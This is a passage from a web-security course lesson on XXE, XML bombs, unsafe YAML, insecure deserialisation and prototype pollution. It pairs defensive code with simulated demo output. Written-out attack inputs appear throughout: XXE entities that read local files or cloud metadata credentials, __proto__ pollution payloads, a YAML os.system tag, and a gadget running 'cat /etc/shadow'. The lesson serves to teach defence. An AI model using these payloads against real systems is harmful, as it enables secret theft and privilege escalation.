<p>Start with an everyday picture. Imagine you manage a modern automated warehouse. Every morning, customers mail in a simple paper packing slip listing what they want: <em>"Room B301, owner Cuong"</em>. You hire a smart warehouse robot to scan each slip and type the fields into your database. The problem is that the robot's factory settings also obey <em>special macro commands</em> printed on the slip — commands you never knew were turned on.</p>
<p>One day, an outsider mails in a packing slip that looks ordinary on the outside, except one hidden line tells the robot: <em>"Before filling in the owner's name, walk into the manager's locked safe, photocopy the master password sheet, and staple it onto the receipt you mail back to me."</em> Another slip tells the robot: <em>"Assemble a working chainsaw from spare parts in the storage room and turn it on."</em> A third slip tells the robot: <em>"Walk over to the master rulebook hanging on the warehouse wall and write 'Everyone is a Manager' at the bottom."</em></p>
<p>You thought you were only <strong>reading text</strong>. In reality, your parser crossed the line between <strong>data</strong> and <strong>executable instructions</strong>.</p>

<p>Before diving into the exploits, let us nail down two fundamental terms from zero:</p>
<ul>
  <li><strong>Parsing:</strong> turning raw text or bytes (like an XML string, a YAML file, or a JSON HTTP body) into structured data your program can work with (strings, numbers, arrays, objects).</li>
  <li><strong>Serialisation and Deserialisation:</strong> <em>serialisation</em> freezes a live in-memory object (its fields, and in some formats its class name and methods) into a string or byte stream so it can be sent over the network, stored in Redis, or placed in a cookie. <em>Deserialisation</em> is the reverse: thawing that string or byte stream back into a live object in RAM.</li>
</ul>

<p><strong>Where do these bugs actually show up in campus projects (SWP391), OJT internships at enterprise shops, and real production backends?</strong> Far more often than students expect:</p>
<ul>
  <li><strong>"We only use JSON!" — except you accept uploads:</strong> importing an <code>.xlsx</code> grade sheet, generating a report from a <code>.docx</code> template, or accepting an <code>.svg</code> logo in a file upload (<a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Lesson 6.2</a>). Under the hood, <code>.svg</code> is pure XML, and <code>.docx</code>/<code>.xlsx</code>/<code>.pptx</code> are ZIP archives full of XML files!</li>
  <li><strong>Enterprise integrations in OJT:</strong> banking gateways, Vietnamese e-invoices (XML format), SAML Single Sign-On assertions, and legacy SOAP services in Java/Spring Boot all speak XML.</li>
  <li><strong>Importing user configs or workflows:</strong> developer tools, CI/CD templates, or Low-Code form builders that parse user-submitted YAML files.</li>
  <li><strong>Merging nested JSON settings in Node.js:</strong> a helper like <code>deepMerge(defaultConfig, req.body)</code> or a query-string parser turning <code>?__proto__[isAdmin]=true</code> into nested object writes — the exact bridge from Mass Assignment (<a href="/courses/web-security/learn?lessonSlug=sec-3-3-mass-assignment">Lesson 3.3</a>) and NoSQL injection (<a href="/courses/web-security/learn?lessonSlug=sec-1-2-nosql">Lesson 1.2</a>) to process-wide Prototype Pollution.</li>
</ul>

<div class="note-ct"><strong>Lesson from a real student production project:</strong> on 14/11/2026, while reproducing upload bugs on a local MinIO lab (no production exploit observed), a real student production backend discovered that two presigned R2 upload routes signed whatever <code>Content-Type</code> the client declared — allowing active formats like HTML, SVG, JS, and XML to land in the media bucket with their active MIME types. The fix routed all upload paths through a shared <code>safePresignContentType()</code> guard that downgrades HTML, SVG, JS, and XML (checked by MIME type <em>or</em> file extension) to <code>application/octet-stream</code>. That incident highlights a core rule of this lesson: <strong>XML and SVG are active, parseable formats — never treat them like harmless plain text or plain pixels.</strong></div>

<p>Keep this four-column map in mind as we unpack each vulnerability family one by one:</p>
<table>
  <thead>
    <tr>
      <th>Vulnerability family</th>
      <th>Input format</th>
      <th>Root cause</th>
      <th>CWE &amp; OWASP Top 10:2025</th>
      <th>Typical blast radius</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>XXE &amp; XML Bomb</strong></td>
      <td>XML, SVG, DOCX, XLSX, SAML, SOAP</td>
      <td>Parser leaves DTD and External Entities enabled</td>
      <td><code>CWE-611</code>, <code>CWE-776</code> · <code>A02:2025</code> (was <code>A05:2021</code>, <code>A4:2017</code>)</td>
      <td>Local file disclosure, SSRF to Cloud Metadata, server memory exhaustion (DoS)</td>
    </tr>
    <tr>
      <td><strong>Unsafe YAML parsing</strong></td>
      <td>YAML (<code>.yml</code> / <code>.yaml</code>)</td>
      <td>Parser evaluates executable or class-instantiating tags (<code>!!js/function</code>, <code>!!javax...</code>)</td>
      <td><code>CWE-502</code> · <code>A08:2025</code> (same <code>A08:2021</code>, was <code>A8:2017</code>)</td>
      <td>Arbitrary JavaScript / Java / Python execution (RCE), YAML alias bomb DoS</td>
    </tr>
    <tr>
      <td><strong>Insecure Deserialisation</strong></td>
      <td>Java binary stream, PHP <code>serialize</code>, Python <code>pickle</code>, Jackson default typing</td>
      <td>Reconstructing arbitrary classes from untrusted bytes triggers "gadget" methods</td>
      <td><code>CWE-502</code> · <code>A08:2025</code> (same <code>A08:2021</code>, was <code>A8:2017</code>)</td>
      <td>Remote Code Execution (RCE), authentication bypass, tampered session state</td>
    </tr>
    <tr>
      <td><strong>Prototype Pollution</strong></td>
      <td>JSON body or URL query string into JS deep merge / path setter</td>
      <td>Writing attacker-controlled keys <code>__proto__</code> or <code>constructor.prototype</code> mutates shared <code>Object.prototype</code></td>
      <td><code>CWE-1321</code> · (JS/Node.js ecosystem hazard; feeds <code>A01:2025</code> / <code>A05:2025</code>)</td>
      <td>Process-wide auth bypass (<code>isAdmin</code>), DOM XSS on client, RCE via Node.js gadgets</td>
    </tr>
  </tbody>
</table>

<h3>2. XXE (XML External Entity) &amp; XML Bomb — when an XML file reads your disk and triggers SSRF</h3>
<p>To understand <strong>XXE (XML External Entity)</strong> from zero, you first need to know one 1990s feature built into the XML standard: <strong>DTD (Document Type Definition)</strong> and <strong>Entities</strong>.</p>
<p>Think of an XML entity as a find-and-replace shortcut (a macro). You already use XML's five built-in predefined entities every time you write HTML: <code>&amp;lt;</code> expands to <code>&lt;</code>, and <code>&amp;amp;</code> expands to <code>&amp;</code>. The XML 1.0 specification also lets a document include a <code>&lt;!DOCTYPE ...&gt;</code> header defining <em>custom entities</em>:</p>
<ul>
  <li><strong>Internal entity:</strong> <code>&lt;!ENTITY school "FPT University"&gt;</code>. Whenever the parser later sees <code>&amp;school;</code> inside a tag, it substitutes <code>FPT University</code>.</li>
  <li><strong>External entity:</strong> <code>&lt;!ENTITY secret SYSTEM "file:///etc/hostname"&gt;</code>. Notice the keyword <code>SYSTEM</code> followed by a URI! You just told the XML parser: <em>"Go open that file on the server's hard drive — or fetch that HTTP URL over the network — and paste its entire contents wherever <code>&amp;secret;</code> appears!"</em></li>
</ul>
<p>That single feature is <strong>XXE (CWE-611)</strong>. When your server parses untrusted XML with DTD and external entities left turned on, the XML parser itself becomes both a <strong>local file reader</strong> and an <strong>SSRF client</strong> (connecting directly back to <a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Lesson 6.1</a>)!</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Attacker crafts XML with DTD</span><span class="lz-d">The attacker uploads a schedule XML (or an <code>.svg</code> / <code>.xlsx</code> file) containing <code>&lt;!DOCTYPE ... [&lt;!ENTITY steal SYSTEM "file:///..."&gt;]&gt;</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Vulnerable parser resolves URI</span><span class="lz-d">Because DTD and external entities are enabled, the parser opens the local file (or fetches <code>http://169.254.169.254/...</code> inside the cloud VPC).</span></div>
  <div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Parser substitutes &amp;steal;</span><span class="lz-d">The secret file contents or Cloud Metadata JSON replace <code>&amp;steal;</code> inside the <code>&lt;owner&gt;</code> element before your business logic even runs.</span></div>
  <div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Secrets leak out</span><span class="lz-d">The app saves or echoes back the parsed <code>owner</code> field in the HTTP response (or error message), handing server secrets straight to the attacker.</span></div>
</div>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-6-3-xml-deser-a1.webp" alt="How XXE turns an XML parser into a local file reader and SSRF proxy: a crafted external entity instruction hidden inside an uploaded XML document tricks the parser into reading private server files and fetching internal cloud metadata, returning both in the parsed output."></p>
<p><em>Above:</em> how XXE hijacks your XML parser from the inside. Notice that your application code never called <code>fs.readFile()</code> or <code>fetch()</code> — the XML parser performed both automatically while obeying the hidden <code>&lt;!ENTITY ... SYSTEM ...&gt;</code> instruction.</p>

<p><strong>What if external entities are blocked, or the server has no secret files to read — is DTD still dangerous?</strong> Yes! Even with <em>internal</em> entities alone (no <code>file://</code> or <code>http://</code> at all), an attacker can launch a <strong>Billion Laughs attack</strong> (also called an <strong>XML Bomb</strong>, <strong>CWE-776</strong>). Entity <code>e1</code> repeats <code>e0</code> eight times; <code>e2</code> repeats <code>e1</code> eight times; <code>e3</code> repeats <code>e2</code> eight times... In our demo below, just <strong>five nested levels</strong> (<code>e0</code>→<code>e5</code>, each ×8) already multiply <code>e0</code> by 8^5 = <strong>32,768 times</strong>; in the classic Billion Laughs payload (<strong>9–10 nested levels</strong>, each ×10 — still under 1 KB of XML text), an unhardened parser tries to expand billions of characters into RAM and crashes your entire backend process with an Out-Of-Memory error! (We will dive deeper into denial-of-service payloads in <a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">Lesson 6.4</a>.)</p>

<p><strong>See all three XML attack mechanisms — and the safe boundary — in a local mechanism simulation.</strong> Note clearly: script <code>chay/sec-6-3-xml-deser/01-xxe-va-xml-bomb-demo.mjs</code> uses minimal hand-written parsers to <strong>simulate the mechanism</strong> without installing a real vulnerable XML library (it reads a disposable fake <code>.env</code> file in <code>os.tmpdir()</code>, logs <code>[SIMULATED-SSRF-FETCH]</code> instead of opening a real HTTP connection, and caps XML Bomb expansion so it cannot freeze your laptop). Only Demo 3 runs a real exploit against the live V8 runtime. Likewise, <code>parseXmlSafe()</code> below is a <strong>zero-dependency toy parser built solely for teaching</strong> — its regex check illustrates rejecting DTD/ENTITY declarations in this demo, whereas in real production code you must <strong>never</strong> parse or filter XML with regex: always configure a real XML parser to disable DTD at the parser level (such as <code>DocumentBuilderFactory.setFeature(...)</code> in Section 5C).</p>

<pre><code class="language-javascript"><span class="tok-comment">// Run locally: node chay/sec-6-3-xml-deser/01-xxe-va-xml-bomb-demo.mjs</span>
<span class="tok-comment">// Toy teaching parser ONLY (zero-dependency demo) — in production, configure a real XML parser (see Section 5C), NEVER regex!</span>
const STANDARD_ENTITIES = Object.freeze({
  amp: '&amp;', lt: '&lt;', gt: '&gt;', quot: '"', apos: "'",
});

export function parseXmlSafe(xml) {
  if (typeof xml !== 'string') {
    throw new Error('ERR_XML_INVALID_TYPE: XML payload must be a string');
  }
  if (Buffer.byteLength(xml, 'utf8') &gt; MAX_XML_BYTES) {
    throw new Error(&#96;ERR_XML_TOO_LARGE: exceeds &#36;{MAX_XML_BYTES} bytes&#96;);
  }
  <span class="tok-comment">// Toy demo check illustrating DTD/ENTITY rejection (production uses real parser config like setFeature, NOT regex)</span>
  if (/&lt;!&#92;s*(DOCTYPE|ENTITY)&#92;b/i.test(xml)) {
    throw new Error('ERR_XML_DTD_FORBIDDEN: DOCTYPE and ENTITY declarations are disabled');
  }
  const roomRaw = xml.match(/&lt;room&gt;([^&lt;]*)&lt;&#92;/room&gt;/)?.[1];
  const ownerRaw = xml.match(/&lt;owner&gt;([^&lt;]*)&lt;&#92;/owner&gt;/)?.[1];
  if (roomRaw === undefined || ownerRaw === undefined) {
    throw new Error('ERR_XML_SCHEMA: missing required &lt;room&gt; or &lt;owner&gt; element');
  }
  return {
    room: decodeStandardEntitiesOnly(roomRaw.trim()),
    owner: decodeStandardEntitiesOnly(ownerRaw.trim()),
  };
}</code></pre>

<div class="out">=== PHASE A: VULNERABLE XML PARSER (DTD + External Entities ENABLED) ===

[UNSAFE] 1) Normal XML booking
  room=B301
  owner=Cuong &amp;amp; Team

[UNSAFE] 2) XXE Attack — Local File Read (file://)
  room=B301
  owner=DB_URL=postgres://labflow:FAKE_DEMO_PASSWORD_2026@127.0.0.1:5432/labflow | JWT_SECRET=FAKE_JWT_DEMO_KEY

[UNSAFE] 3) XXE Attack — SSRF to Cloud Metadata (169.254.169.254)
  [SIMULATED-SSRF-FETCH] XML parser requested http://169.254.169.254/latest/meta-data/iam/security-credentials/labflow-role
  room=B301
  owner={"Role":"labflow-ec2-role","AccessKeyId":"ASIA_FAKE_DEMO_KEY","Token":"FAKE_IMDS_TOKEN"}

[UNSAFE] 4) XML Bomb — Billion Laughs (nested entity expansion)
  BOMB DETECTED! input=381 bytes -&gt; expanded&gt;204800 bytes (capped at 524362 bytes, expansions=37449)

=== PHASE B: HARDENED XML PARSER (DTD &amp; ENTITY DISABLED) ===

[SAFE] 1) Normal XML booking
  PASS -&gt; room=B301 | owner=Cuong &amp; Team

[SAFE] 2) XXE Attack — Local File Read (file://)
  BLOCKED -&gt; ERR_XML_DTD_FORBIDDEN: DOCTYPE and ENTITY declarations are disabled

[SAFE] 3) XXE Attack — SSRF to Cloud Metadata (169.254.169.254)
  BLOCKED -&gt; ERR_XML_DTD_FORBIDDEN: DOCTYPE and ENTITY declarations are disabled

[SAFE] 4) XML Bomb — Billion Laughs (nested entity expansion)
  BLOCKED -&gt; ERR_XML_DTD_FORBIDDEN: DOCTYPE and ENTITY declarations are disabled</div>

<p>Read two details in the output carefully:</p>
<ul>
  <li><strong>On Payload #1 (<code>[UNSAFE] 1)</code>):</strong> notice <code>owner=Cuong &amp;amp; Team</code> does not decode <code>&amp;amp;</code> into <code>&amp;</code> — the simplified vulnerable demo parser does not decode XML's five standard entities; that is purely a detail of the simulation, whereas <code>parseXmlSafe()</code> decodes standard entities into <code>Cuong &amp; Team</code>.</li>
  <li><strong>On Payload #4 (XML Bomb):</strong> just <strong>381 bytes</strong> of XML with <strong>five nested levels ×8</strong> (expanding <code>e0</code> 32,768 times) blew up to <strong>524,362 bytes</strong>, where the demo stopped right after crossing its built-in <code>204,800</code>-byte safety cap. Remember that <strong>524,362 bytes is only this demo's safety ceiling</strong>, not the true size a classic 9–10-level ×10 Billion Laughs payload reaches in RAM (billions of characters / gigabytes).</li>
</ul>

<p><strong>Cloud defense in depth for Payload #3 (IMDSv1 vs. IMDSv2):</strong> Payload #3 hits AWS's legacy <strong>IMDSv1</strong> endpoint (<code>GET /latest/meta-data/...</code>). Enforcing <strong>IMDSv2</strong> requires an initial <code>PUT</code> request to <code>/latest/api/token</code> with a custom header (<code>X-aws-ec2-metadata-token-ttl-seconds</code>) before reading credentials — and because XXE can only issue simple <code>GET</code> requests without custom headers, enabling IMDSv2 (and setting <code>HttpPutResponseHopLimit=1</code> for containers) makes stealing IAM credentials via XXE/SSRF far harder. Treat IMDSv2 strictly as <strong>defense in depth</strong>: it does <em>not</em> replace disabling DTD in your XML parser, because XXE can still read local files, probe other internal HTTP services, and trigger XML Bombs.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — "I wrote a regex to strip <code>file://</code> and <code>/etc/passwd</code> before parsing XML, so XXE is fixed."</strong> Wrong on three counts! First, XXE still triggers SSRF via <code>http://169.254.169.254/...</code> or internal Docker hosts without ever using <code>file://</code>. Second, XML supports alternative encodings (UTF-16, UTF-7), whitespace tricks, and DTD <em>parameter entities</em> (<code>%xxe;</code>) that load an external DTD file from the attacker's server and bypass naive string filters. Third, a Billion Laughs XML Bomb uses <em>zero</em> URLs at all. Never blacklist strings inside XML — <strong>disable DTD processing completely in your XML parser configuration</strong> (or stop accepting XML and use JSON whenever the protocol is under your control).</p></div>

<h3>3. Unsafe YAML and Insecure Deserialisation — when text instantiates live code</h3>
<p>Many developers think: <em>"Okay, XML is old and weird — we use YAML and object serialisation instead, so we are safe."</em> Unfortunately, both YAML and binary/polymorphic deserialisers can be <strong>even more dangerous than XXE</strong> because instead of merely reading files, they can execute arbitrary code (RCE) directly inside your server process!</p>

<p><strong>Why is YAML dangerous?</strong> Most people know YAML as a friendly config format for <code>docker-compose.yml</code> or GitHub Actions. What many developers do not realise is that the full YAML specification supports <strong>type tags</strong> starting with <code>!</code> or <code>!!</code>, instructing the parser to construct arbitrary language objects or executable functions:</p>
<ul>
  <li><strong>Node.js (<code>js-yaml</code>):</strong> in older <code>js-yaml</code> v3, <code>yaml.load()</code> used a permissive schema that allowed <code>!!js/function</code> (running arbitrary JavaScript!) — developers had to remember to call <code>yaml.safeLoad()</code>. Starting in <strong><code>js-yaml</code> v4</strong>, <code>yaml.load()</code> became safe by default (removing dangerous JS function/regexp tags from the default schema), and you can restrict it even further with <code>{ schema: yaml.JSON_SCHEMA }</code>.</li>
  <li><strong>Java / Spring Boot (SnakeYAML):</strong> in SnakeYAML 1.x, calling <code>new Yaml().load(untrustedString)</code> enabled arbitrary Java class instantiation via tags like <code>!!javax.script.ScriptEngineManager [...]</code> (tracked as <strong>CVE-2022-1471</strong>). Upgrade to <strong>Spring Boot 3.1+ (SnakeYAML 2.x)</strong> (note that Spring Boot 3.0.x still shipped SnakeYAML 1.33): SnakeYAML 2.x blocks arbitrary class instantiation by default, yet you should still explicitly pass <code>new SafeConstructor(new LoaderOptions())</code> (with alias and nesting depth limits) whenever parsing untrusted external YAML.</li>
  <li><strong>Python (PyYAML):</strong> calling <code>yaml.load(data, Loader=yaml.Loader)</code> allows <code>!!python/object/apply:os.system ["..."]</code>; always call <code>yaml.safe_load(data)</code>.</li>
</ul>

<p><strong>What about Insecure Deserialisation (CWE-502)?</strong> Every major language once shipped a "convenient" object serialiser that freezes and thaws entire object graphs — Java's <code>ObjectInputStream.readObject()</code>, PHP's <code>unserialize()</code>, Python's <code>pickle.loads()</code>, and npm's notorious legacy package <code>node-serialize</code> (which encoded functions under a <code>_&#36;&#36;ND_FUNC&#36;&#36;_</code> marker and ran <code>eval()</code> on them!). Even when a format cannot carry raw source code — such as Java's binary stream or Jackson JSON with <code>enableDefaultTyping()</code> — an attacker sends a payload naming a <em>completely different class</em> that already exists on your server's classpath (called a <strong>gadget</strong>). When the deserialiser instantiates that class or invokes its lifecycle hook (<code>readObject()</code>, <code>toString()</code>, <code>hashCode()</code>, or a constructor), a chain of existing library classes (a <strong>gadget chain</strong>) executes arbitrary OS commands before your own controller method even receives the returned object!</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Safest layer</span><span class="lz-v"><strong>Pure data-only formats + strict schema validation:</strong> <code>JSON.parse()</code> + Zod/Ajv (Node.js) or Jackson plain DTOs without default typing (Spring Boot), or Protocol Buffers. Only primitives, arrays, and plain objects — zero arbitrary class instantiation or function evaluation.</span></div>
  <div class="lz-layer"><span class="lz-k">Safe YAML</span><span class="lz-v"><strong>Data-only YAML schema:</strong> <code>js-yaml</code> v4 with <code>JSON_SCHEMA</code>, Python <code>yaml.safe_load()</code>, Java SnakeYAML <code>SafeConstructor</code> — forbids all custom <code>!</code> / <code>!!</code> type tags and sets alias/size limits.</span></div>
  <div class="lz-layer"><span class="lz-k">Dangerous layer</span><span class="lz-v"><strong>Polymorphic / executable deserialisers:</strong> Java <code>ObjectInputStream</code> without <code>ObjectInputFilter</code>, Jackson <code>enableDefaultTyping()</code>, SnakeYAML 1.x default <code>Yaml()</code>, Python <code>pickle.loads()</code>, PHP <code>unserialize()</code>, <code>js-yaml</code> v3 <code>yaml.load()</code>, <code>node-serialize</code>. Never feed untrusted bytes into this layer!</span></div>
</div>

<p><strong>Simulate unsafe YAML tags, polymorphic <code>$type</code> gadget instantiation, and verify real HMAC-SHA256 integrity:</strong> script <code>chay/sec-6-3-xml-deser/02-yaml-va-deser-nguy-hiem.mjs</code> uses minimal hand-written parsers to <strong>simulate the mechanism</strong> of legacy <code>js-yaml</code> v3 (evaluating <code>!!js/function</code> via <code>new Function()</code>) and polymorphic deserialisers (<code>$type</code> gadget lookup) — it does <em>not</em> import the real <code>js-yaml</code> package. Phase B shows data-only rejection, and Phase C runs real HMAC-SHA256 verification using Node's built-in <code>node:crypto</code> (<code>crypto.timingSafeEqual</code>):</p>

<pre><code class="language-javascript"><span class="tok-comment">// Run locally: node chay/sec-6-3-xml-deser/02-yaml-va-deser-nguy-hiem.mjs</span>
<span class="tok-comment">// Safe data-only deserialiser (excerpt from chay/sec-6-3-xml-deser/02-yaml-va-deser-nguy-hiem.mjs)</span>
export function deserializeSafeUserPreference(jsonText) {
  const raw = JSON.parse(jsonText);
  if (raw === null || typeof raw !== 'object' || Array.isArray(raw)) {
    throw new Error('ERR_INVALID_PAYLOAD: expected a plain JSON object');
  }
  if (Object.hasOwn(raw, '&#36;type')) {
    throw new Error(&#96;ERR_UNALLOWED_TYPE: polymorphic &#36;type field is forbidden (&#36;{raw.&#36;type})&#96;);
  }
  const theme = typeof raw.theme === 'string' &amp;&amp; ALLOWED_THEMES.has(raw.theme) ? raw.theme : null;
  const lang = typeof raw.lang === 'string' &amp;&amp; ALLOWED_LANGS.has(raw.lang) ? raw.lang : null;
  if (!theme || !lang) {
    throw new Error('ERR_SCHEMA_MISMATCH: theme must be light|dark and lang must be vi|en');
  }
  <span class="tok-comment">// Always instantiate ONLY the fixed expected class with validated fields</span>
  return new UserPreference({ theme, lang });
}</code></pre>

<div class="out">=== PHASE A: UNSAFE YAML &amp; POLYMORPHIC DESERIALIZER ===
[UNSAFE YAML] Benign: { theme: 'dark', lang: 'vi' }
[UNSAFE YAML] Attack: {
  theme: 'dark',
  banner: '[RCE_PROOF] executed inside Node.js pid=31678'
}
[UNSAFE DESER] Attack instantiated class: InternalMaintenanceTask
[UNSAFE DESER] Side effect: [GADGET_TRIGGERED] InternalMaintenanceTask initialized with command="cat /etc/shadow"

=== PHASE B: SAFE DATA-ONLY PARSING ===
[SAFE YAML] Benign -&gt; PASS: { theme: 'dark', lang: 'vi' }
[SAFE YAML] Attack -&gt; BLOCKED: ERR_UNSAFE_YAML_TAG: custom YAML tags are forbidden (!!js/function)
[SAFE DESER] Benign -&gt; PASS: UserPreference { theme: 'dark', lang: 'vi' }
[SAFE DESER] Attack -&gt; BLOCKED: ERR_UNALLOWED_TYPE: polymorphic $type field is forbidden (InternalMaintenanceTask)

=== PHASE C: HMAC-SHA256 INTEGRITY FOR CLIENT-ROUNDTRIPPED JSON ===
[HMAC] Valid token verified -&gt; { theme: 'dark', lang: 'vi' }
[HMAC] Tampered token -&gt; BLOCKED: ERR_TOKEN_TAMPERED: HMAC signature mismatch</div>

<p>Look closely at Phase A's <code>[UNSAFE YAML] Attack</code> line: in our mechanism simulation of legacy <code>js-yaml</code> v3, evaluating a <code>!!js/function</code> tag executed <code>process.pid</code> right inside Node.js, illustrating why turning YAML type tags into code execution is fatal! And in <code>[UNSAFE DESER]</code>, the application expected a harmless <code>UserPreference</code>, yet trusting <code>$type</code> from the client allowed the attacker to instantiate <code>InternalMaintenanceTask</code> instead.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — "We Base64-encoded our serialised state inside a cookie (or hidden form field), so users cannot read or tamper with it."</strong> Base64 is <strong>encoding, NOT encryption and NOT a signature</strong>! Any attacker spots a Base64 cookie starting with <code>rO0AB</code> (Java serialisation magic bytes) or <code>Tzo</code> (PHP object) or <code>eyJ</code> (JSON) in two seconds, decodes it, injects a gadget payload, re-encodes it, and sends it back. Whenever you must round-trip state through a browser, store <strong>pure JSON data only</strong> (or keep state server-side in Redis/PostgreSQL and send only an opaque random session ID — <a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">Lesson 4.2</a>), and verify an <strong>HMAC-SHA256 signature</strong> using constant-time comparison (<code>crypto.timingSafeEqual</code>) <em>before</em> parsing.</p></div>

<h3>4. Prototype Pollution — the JavaScript &amp; Node.js nightmare</h3>
<p>Now you might ask: <em>"Great! In Node.js we only use <code>JSON.parse()</code>. It never runs functions and never instantiates arbitrary classes. Does that mean our JSON APIs are immune to dangerous parsing?"</em></p>
<p><strong>No — because JavaScript has a hidden superpower called the Prototype Chain, and abusing it causes Prototype Pollution (CWE-1321)!</strong></p>

<p>Let us build the mental model from zero with an everyday picture. Imagine a university classroom where every student has their own personal notebook (an ordinary JS object like <code>const student = { name: "Cuong" }</code>). Hanging on the front wall of the school is one shared <strong>Master Rulebook</strong> (<code>Object.prototype</code>). Whenever a teacher asks a question about a student — say, <code>student.isAdmin</code> — JavaScript checks the student's personal notebook first. If <code>isAdmin</code> is not written there, JavaScript does <em>not</em> give up yet: it walks up to the shared Master Rulebook (<code>Object.prototype</code>) and checks there! Normally, <code>Object.prototype</code> has no <code>isAdmin</code> entry, so <code>student.isAdmin</code> safely returns <code>undefined</code>.</p>
<p>Now imagine an attacker discovers a way to sneak a pen up to the front wall and scribble <code>isAdmin = true</code> onto the shared <strong>Master Rulebook</strong> (<code>Object.prototype</code>). Suddenly, <strong>every single plain object in the entire Node.js server process</strong> that does not explicitly define its own <code>isAdmin</code> property now evaluates <code>user.isAdmin === true</code> — even brand-new objects created five minutes later for completely different users!</p>

<p><strong>How does an attacker reach <code>Object.prototype</code> from plain JSON?</strong> Watch a subtle JavaScript detail that surprises even experienced Node.js developers:</p>
<ul>
  <li>In a JavaScript source-code literal <code>const a = { __proto__: { isAdmin: true } }</code>, the engine treats <code>__proto__</code> as special syntax setting <code>a</code>'s prototype.</li>
  <li>In <code>JSON.parse('{"__proto__":{"isAdmin":true}}')</code>, however, <code>JSON.parse()</code> treats <code>"__proto__"</code> as an <strong>ordinary own enumerable string key</strong>! Calling <code>Object.keys(parsed)</code> literally returns <code>['__proto__']</code>.</li>
  <li>By itself, <code>JSON.parse()</code> did <em>not</em> pollute anything yet. The explosion happens one line later when your backend passes <code>parsed</code> into a careless recursive <code>deepMerge(target, source)</code>, object clone, or dot-path setter like <code>set(obj, "__proto__.isAdmin", true)</code>! When the merge executes <code>target["__proto__"]</code>, JavaScript resolves that accessor straight to <strong><code>Object.prototype</code></strong>, and the recursive step writes <code>Object.prototype["isAdmin"] = true</code>!</li>
</ul>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-6-3-xml-deser-a2.webp" alt="How JavaScript Prototype Pollution poisons every object in memory versus safe merging: on the left, an unguarded deep merge lets a malicious key climb upward and mutate the shared Object.prototype blueprint so every separate user object inherits a privileged flag; on the right, blocking dangerous keys and using null-prototype objects keeps the shared blueprint spotless."></p>
<p><em>Above:</em> why Prototype Pollution is a process-wide catastrophe. Poisoning the single shared <code>Object.prototype</code> blueprint (top left) instantly changes property lookups across every separate user object below it; blocking dangerous keys and using <code>Object.create(null)</code> (right) stops the payload before it can ever climb upward.</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">1. Source</span><span class="lz-t">Untrusted JSON or query string</span><span class="lz-d">Attacker sends <code>{"__proto__":{"isAdmin":true}}</code> or <code>{"constructor":{"prototype":{"role":"admin"}}}</code> (or query string <code>?__proto__[isAdmin]=true</code>).</span></div>
  <div class="lz-step"><span class="lz-k">2. Sink</span><span class="lz-t">Recursive merge / path setter</span><span class="lz-d">A careless <code>deepMerge(prefs, req.body)</code> or <code>setByPath(cfg, key, val)</code> traverses <code>target["__proto__"]</code> or <code>target["constructor"]["prototype"]</code>.</span></div>
  <div class="lz-step"><span class="lz-k">3. Pollution</span><span class="lz-t">Object.prototype is mutated</span><span class="lz-d">The shared root prototype in V8 RAM now carries <code>isAdmin: true</code> or <code>shell: "/bin/sh"</code> for the entire lifetime of the Node.js process.</span></div>
  <div class="lz-step"><span class="lz-k">4. Gadget</span><span class="lz-t">Unrelated code reads missing key</span><span class="lz-d">Auth checks (<code>if (user.isAdmin)</code>), <code>child_process.spawn()</code> options (<code>options.shell</code> and <code>options.env</code> carrying <code>NODE_OPTIONS</code>), template engines, or ORM query options inherit the attacker's value!</span></div>
</div>

<p><strong>Watch Prototype Pollution happen LIVE inside V8 right now.</strong> Unlike Demos 1 and 2 (which simulate vulnerable parsers), script <code>chay/sec-6-3-xml-deser/03-prototype-pollution-va-va-loi.mjs</code> runs <strong>for real on V8</strong> — actually polluting <code>Object.prototype</code> inside Node.js (and safely cleaning it up inside <code>finally</code> blocks), proving three critical facts: (1) a brand-new untouched student object suddenly becomes <code>isAdmin: true</code>; (2) a half-baked fix that only blocks <code>__proto__</code> is instantly bypassed using <code>constructor.prototype</code> (the same <code>constructor.prototype</code> vector exploited in Lodash <code>CVE-2019-10744</code>); and (3) Node.js's built-in <code>--disable-proto=throw</code> flag plus <code>safeDeepMerge</code> + <code>Object.create(null)</code> shut it down completely.</p>

<p><strong>Quick syntax guide for two modern JavaScript tools used below:</strong></p>
<ul>
  <li><code>Object.hasOwn(obj, key)</code> (ES2022 / Node 16.9+): returns <code>true</code> <em>only</em> if <code>key</code> lives directly on <code>obj</code> itself — it ignores inherited keys from <code>Object.prototype</code> (unlike <code>key in obj</code> or <code>obj[key]</code>).</li>
  <li><code>Object.create(null)</code>: creates a dictionary object whose prototype is <code>null</code> instead of <code>Object.prototype</code> — it has <em>no</em> <code>__proto__</code>, <em>no</em> <code>constructor</code>, and cannot be climbed or polluted via prototype inheritance!</li>
</ul>

<pre><code class="language-javascript"><span class="tok-comment">// Run locally: node chay/sec-6-3-xml-deser/03-prototype-pollution-va-va-loi.mjs</span>
<span class="tok-comment">// Production-grade merge guard (excerpt from chay/sec-6-3-xml-deser/03-prototype-pollution-va-va-loi.mjs)</span>
const FORBIDDEN_KEYS = new Set(['__proto__', 'constructor', 'prototype']);

export function safeDeepMerge(target, source, maxDepth = 10, depth = 0) {
  if (depth &gt; maxDepth) {
    throw new Error(&#96;ERR_MERGE_DEPTH: nesting exceeds max depth &#36;{maxDepth}&#96;);
  }
  if (!isPlainObject(target) || !isPlainObject(source)) return target;

  for (const key of Object.keys(source)) {
    if (FORBIDDEN_KEYS.has(key)) {
      throw new Error(&#96;ERR_PROTOTYPE_POLLUTION_BLOCKED: forbidden key "&#36;{key}"&#96;);
    }
    const srcVal = source[key];
    if (isPlainObject(srcVal)) {
      const existing = Object.hasOwn(target, key) ? target[key] : undefined;
      if (!isPlainObject(existing)) {
